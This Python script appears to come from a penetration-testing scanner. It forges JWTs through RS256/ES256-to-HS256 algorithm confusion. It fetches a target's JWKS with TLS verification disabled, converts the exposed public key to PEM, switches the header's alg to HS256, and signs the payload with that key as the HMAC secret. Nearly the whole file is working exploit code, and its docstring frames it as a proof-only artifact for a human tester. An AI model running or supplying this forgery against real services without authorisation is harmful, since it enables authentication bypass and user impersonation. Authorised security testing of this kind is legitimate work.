#!/usr/bin/env python3
"""
jwt_forge_confusion.py — completes jwt_analyze()'s RS256/ES256 branch
(scans/js_scans.sh). That function already finds a JWKS exposed at the
same host as a found RS256/ES256 JWT (the public key an attacker would
reuse as an HS256 secret in an algorithm-confusion attack) but stopped
short of forging+verifying, because that needs a JWK -> PEM conversion,
real crypto-library territory, not a proportionate bash addition.

This script does exactly that conversion, using libraries already
present in the image (`cryptography`, confirmed installed via
`docker run ... python3 -c 'import cryptography'`, pulled in
transitively — no Dockerfile change needed):

  1. Fetch the JWKS, pick the right key (match by "kid" if the original
     header has one, else the first key whose "kty" this script knows
     how to convert).
  2. Build a real PEM public key from the JWK's raw numbers (RSA: n/e;
     EC: crv/x/y).
  3. Rewrite the header's "alg" to HS256 (every other header field is
     left untouched), re-encode it, and HMAC-SHA256-sign
     "<new_header_b64>.<payload_b64>" using the PEM bytes themselves as
     the secret — the classic confusion: a verifier that checks RS256/
     ES256 signatures against this exact public key, but accepts
     alg=HS256 too, will treat that same key as a valid HMAC secret.
  4. Print the forged token to stdout. Nothing is sent to the target —
     this only proves the confusion is mathematically possible with the
     exposed key, it does not try the token against any endpoint
     (jwt_analyze() doesn't know which endpoint consumes this JWT; that
     confirmation step is for the human pentester, with the artifact
     this script produces).

Any failure (JWKS unreachable, no usable key, unsupported kty) exits 1
with nothing on stdout — the caller (jwt_analyze()) treats empty stdout
as "forge didn't work", same quiet-failure convention import_secret_rules.py
and other support scripts in this directory already use.

Args: --jwks-url <url> --header-b64 <original header, base64url>
      --payload-b64 <original payload, base64url, left untouched>
Output (stdout): the forged token, or nothing on failure.
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
from typing import Optional

import requests
from cryptography.hazmat.primitives.asymmetric import ec, rsa
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat


def b64url_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def int_from_b64url(seg: str) -> int:
    return int.from_bytes(b64url_decode(seg), "big")


def jwk_to_pem(jwk: dict) -> bytes:
    kty = jwk.get("kty")
    if kty == "RSA":
        n = int_from_b64url(jwk["n"])
        e = int_from_b64url(jwk["e"])
        public_key = rsa.RSAPublicNumbers(e, n).public_key()
    elif kty == "EC" and jwk.get("crv") == "P-256":
        x = int_from_b64url(jwk["x"])
        y = int_from_b64url(jwk["y"])
        public_key = ec.EllipticCurvePublicNumbers(x, y, ec.SECP256R1()).public_key()
    else:
        raise ValueError(f"unsupported kty/crv: {kty}/{jwk.get('crv')}")
    return public_key.public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo)


def pick_key(jwks: dict, kid: Optional[str]) -> dict:
    keys = jwks.get("keys", [])
    if not keys:
        raise ValueError("JWKS has no keys")
    if kid:
        for k in keys:
            if k.get("kid") == kid:
                return k
    for k in keys:
        if k.get("kty") in ("RSA", "EC"):
            return k
    raise ValueError("no RSA/EC key found in JWKS")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--jwks-url", required=True)
    parser.add_argument("--header-b64", required=True)
    parser.add_argument("--payload-b64", required=True)
    args = parser.parse_args()

    try:
        header = json.loads(b64url_decode(args.header_b64))
        resp = requests.get(args.jwks_url, timeout=10, verify=False)
        resp.raise_for_status()
        jwks = resp.json()
        jwk = pick_key(jwks, header.get("kid"))
        pem = jwk_to_pem(jwk)

        forged_header = dict(header)
        forged_header["alg"] = "HS256"
        header_b64_new = b64url_encode(json.dumps(forged_header, separators=(",", ":")).encode())

        signing_input = f"{header_b64_new}.{args.payload_b64}"
        signature = hmac.new(pem, signing_input.encode(), hashlib.sha256).digest()
        forged_token = f"{signing_input}.{b64url_encode(signature)}"

        print(forged_token)
        return 0
    except Exception:
        return 1


if __name__ == "__main__":
    sys.exit(main())
